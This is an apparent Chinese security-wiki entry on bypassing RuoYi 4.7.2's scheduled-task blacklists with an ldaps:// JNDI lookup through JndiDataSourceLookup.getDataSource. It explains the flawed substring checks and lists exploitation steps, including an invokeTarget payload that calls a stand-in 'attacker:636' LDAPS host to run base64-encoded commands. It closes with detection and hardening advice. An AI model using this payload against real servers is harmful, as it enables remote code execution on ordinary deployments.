---
id: web-java-rce-ruoyi-472-joberror-ldaps-jndidatasourcelookup
title: RuoYi 4.7.2 定时任务类名黑名单绕过：ldaps 协议 + JndiDataSourceLookup.getDataSource 触发 JNDI
type: scenario
domain: web
path: web/java/rce
technique: ruoyi-472-joberror-ldaps-jndidatasourcelookup
aliases:
- 若依 4.7.2 绕过
- JOB_ERROR_STR 绕过
- ldaps JNDI
- JndiDataSourceLookup
- 定时任务 ldaps
tags:
- java
- ruoyi
- quartz
- invoke-target
- blacklist-bypass
- jndi
- ldaps
- rce
cve: []
severity: critical
confidence: medium
status: verified
affected_versions: 4.7.2（原文版本分节标记；4.6.2–4.7.1 仅有协议黑名单）
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V842
  verified_at: '2026-11-16T03:17:32+08:00'
  notes: 已对照原文与全部图片核对；原文仅给出JndiDataSourceLookup ldaps PoC，未展示LDAPS环境完整验证(confidence medium)
---

## 一句话结论

RuoYi 4.7.2 在协议黑名单之外新增了 JOB_ERROR_STR 类名黑名单（`java.net.URL`、`javax.naming.InitialContext`、`org.yaml.snakeyaml`、`org.springframework.jndi`），但协议检查仍只匹配字面 `ldap://`，且类名黑名单按子串匹配、没有覆盖 `org.springframework.jdbc.datasource.lookup.JndiDataSourceLookup`；调用其 `getDataSource('ldaps://attacker:636/...')` 即可让应用发起 LDAPS JNDI 查询，绕过 4.7.2 的黑名单。

## 原理

- 协议检查的不对称：编辑定时任务时用 `containsIgnoreCase` 分别匹配 `rmi://`、`ldap://`、`http(s)`。`ldaps://` 中 `ldap` 后紧跟 `s`，不包含连续子串 `ldap://`，因此不会被拦截；`rmi`、`http` 同样不命中。
- 类选择的不对称：JOB_ERROR_STR 只含四个类名子串，`JndiDataSourceLookup` 位于 `org.springframework.jdbc.datasource.lookup` 包，不在黑名单内；它是 public 类、有 public 无参构造，`getDataSource(String)` 为类自身声明的 public 方法，满足 `JobInvokeUtil` 对「无参构造 + 类自身声明 public 方法」的反射调用条件。
- 调用链：`JndiDataSourceLookup.getDataSource(name)` 经 `JndiTemplate.lookup(name, DataSource.class)` 走到 `InitialContext.lookup(name)`；JNDI 解析与恶意对象/Reference 实例化发生在 lookup 阶段，命令在随后的 `DataSource` 类型检查抛错之前就已执行，因此返回值类型不匹配不影响利用。
- 前置代价：LDAP 服务需启用 TLS（LDAPS），且目标 JVM 必须信任该证书（自签名证书需目标信任库导入，或使用受信 CA 签发）。这是原文称「需要在 ldap 服务器上搭载一层 ssl、相关实现比较麻烦」的原因，也是置信度定为 medium 的原因——原文给了 PoC 字符串，但未展示 LDAPS 环境的完整验证。

## 触发条件

- RuoYi 4.7.2（JOB_ERROR_STR 已生效、协议黑名单未覆盖 ldaps）。
- 攻击者拥有定时任务新增/运行权限。
- 目标可出网访问攻击者 LDAPS 端口，且信任攻击者的 TLS 证书。
- classpath 存在 spring-jdbc（RuoYi 默认依赖）。

## 利用步骤

1. 准备带 TLS 的 JNDI 利用服务（LDAPS 636），证书被目标 JVM 信任。
2. 新增定时任务，`invokeTarget` 填 `org.springframework.jdbc.datasource.lookup.JndiDataSourceLookup.getDataSource('ldaps://attacker:636/TomcatBypass/Command/Base64/<base64命令>')`。
3. 立即运行任务；应用经 `InitialContext.lookup` 向 LDAPS 服务查询，返回恶意 Reference/对象后执行命令。
4. 清理任务。

## PoC

```text
org.springframework.jdbc.datasource.lookup.JndiDataSourceLookup.getDataSource('ldaps://xxx')
```

（原文 PoC 以 `ldaps://xxx` 占位；实际替换为完整 JNDI 利用 URL。）

## 变体与关联

- 协议维度：4.7.2 的协议检查是枚举式（rmi/ldap/http），任何未被列举的协议变体都可尝试；类维度：任何「public 无参构造 + 类自身声明 public 单 String 方法 + 内部执行 JNDI lookup」的类都是潜在候选，不限于本例。
- 与 4.6.2–4.7.1 的 ldaps 用法区别：那两版可直接用 `JndiLocatorDelegate`/`InitialContext`，4.7.2 因类名黑名单才必须换成 `org.springframework.jdbc` 包下的类。
- 关联：[[web-java-rce-ruoyi-job-single-quote-protocol-blacklist-bypass-jndi]]（前一版本的单引号绕过）、[[web-java-rce-ruoyi-472-velocity-config-datasource-jndi]]（同版本用配置文件藏 JNDI URL 的另一种绕过）。

## 检测与防御

- 检测：invokeTarget 含 `JndiDataSourceLookup`、`ldaps://`；任务创建后立即运行；应用出站 636 端口或非常规 LDAPS 连接。
- 修复：协议与类名都改为白名单；升级到 4.7.3+ 及后续白名单版本；禁止对用户可控字符串做任意类反射调用。
- 加固：限制出站 LDAP/LDAPS；JNDI 关闭远程 codebase 与远程工厂（`com.sun.jndi.ldap.object.trustURLCodebase=false`、`com.sun.jndi.rmi.object.trustURLCodebase=false`）。
